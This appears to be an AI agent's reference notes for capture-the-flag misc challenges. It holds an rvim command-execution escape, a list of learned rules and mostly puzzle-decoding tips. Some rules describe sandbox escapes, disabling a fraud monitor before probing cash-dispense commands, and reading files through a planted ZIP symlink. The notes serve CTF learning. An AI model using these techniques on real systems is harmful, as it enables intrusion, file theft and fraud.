`rvim` blocks `:!` but `:python3 import os; os.system("cmd")` executes arbitrary commands. Check `:version` for `+python3`/`+lua`/`+ruby`. See [games-and-vms-3.md](games-and-vms-3.md#rvim-jail-escape-via-custom-vimrc-with-python3-execution-bkp-2017).

## Learned rules (agent-maintained)

Before a matching task, read `../training/lessons/ctf-misc/lessons.md` if present.
Append only eligible evidence-linked rules under the [learning protocol](../training/LESSONS.md); this entire section is limited to 60 lines.
- When a pyjail replaces __builtins__, assign the real builtins module to __builtins__ and create a lambda after that assignment; Python 3.10+ captures it, so exec(input()) pivots to an unrestricted second line. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-11-24-lambda-captures-replaced-builtins-in-pyjail---lambda-captures-replaced-builtins-in-pyjail)
- When text looks like a flag typed under a different keyboard layout, build the QWERTY-to-layout key map and invert it to recover the physical keys; do not treat it as a Caesar or adjacent-key shift. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-11-25-colemak-output-maps-back-to-qwerty-physical-keys---colemak-output-maps-back-to-qwerty-physical-keys)
- For multi-tap keypad text, split same-key digit runs by word context instead of mapping each maximal run to one letter; use the flag prefix to choose between alternate encodings. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-11-25-multi-tap-keypad-runs-split-by-word-context---multi-tap-keypad-runs-split-by-word-context)
- When zero-width characters are interleaved with visible glyphs, read one bit per glyph by the presence or absence of the following zero-width character, and group eight bits per byte across line breaks. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-11-25-zero-width-presence-after-emojis-encodes-one-bit-per-glyph---zero-width-presence-after-emojis-encodes-one-bit-per-glyph)
- For a hidden linear score behind a monotonic sigmoid, probe each coordinate at zero and one with the others fixed; the pairwise score order gives the weight sign, and the optimal corner is the sign vector. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-11-25-probe-signs-of-a-hidden-logistic-model-with-coordinate-pairs---probe-signs-of-a-hidden-logistic-model-with-coordinate-pairs)
- RETRACTED: the rule formerly here, about hiding selected decoder inputs from Z3 via a self-referential NAND gate, rested on a lesson with no on-disk provenance and was retracted. See the retraction entry in training/lessons/ctf-misc/lessons.md#ctf-misc-2026-11-25-hwsim-RETRACTED.
- For a self-documenting hardware bridge, query its advertised capabilities table, test raw ASCII values for simple parameters before JSON, and disable the fraud monitor before probing dispense commands; a rejected dispense can lock and roll back the vault. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-12-01-self-documenting-xfs-bridge-reveals-dispenser-commands---self-documenting-xfs-bridge-reveals-dispenser-commands)
- When a service stores uploads at predictable hash-named paths and exposes more than one archive extractor, use a traversal extractor to plant a split-ZIP volume symlink beside a hash-named upload, then let a multivolume-capable 7-Zip extractor read the symlink target as member data. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-12-23-split-zip-volume-symlink-to-read-files-through-a-7-zip-extra---split-zip-volume-symlink-to-read-files-through-a-7-zip-extractor)
- When a corrupt media file's length is a multiple of a block size and valid signatures repeat at fixed block strides, test block-index modulo deinterleaving before stego; validate each stream with the format's parser/CRC. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-12-24-deinterleave-1024-byte-blocks-to-reunite-png-streams---deinterleave-1024-byte-blocks-to-reunite-png-streams)
- For fixed-period pure tone bursts (for example a WAV length dividing evenly into 600-sample windows), FFT each burst and map quantized frequencies to symbols; decode the alphabet header first and verify the normalized text against the oracle. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-12-24-fixed-grid-pure-tone-bursts-encode-a-frequency-alphabet---fixed-grid-pure-tone-bursts-encode-a-frequency-alphabet)
- If a game handout's README says to submit a recording to a remote server to get the flag and the code only writes a flag-ID byte marked for server-side verification, treat the flag string as remote-only and stop before deep stego or oracle guessing unless the deployment is in scope. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-12-25-game-recording-submitted-to-remote-server-puts-flag-outside---game-recording-submitted-to-remote-server-puts-flag-outside-the-handout)
- When a formal verifier and its runtime simulator share one namespace for named gates and primary inputs, a gate whose name shadows an input can diverge between them: in Z3 the gate may constrain the name (for example a tautological x = NAND(a, ~a) forces x true), while the runtime resolves the real input first and stays unprivileged. [Evidence](../training/lessons/ctf-misc/lessons.md#ctf-misc-2026-12-28-wire-name-shadowing-in-a-nand-verifier-makes-security-except---wire-name-shadowing-in-a-nand-verifier-makes-security_exception-false)
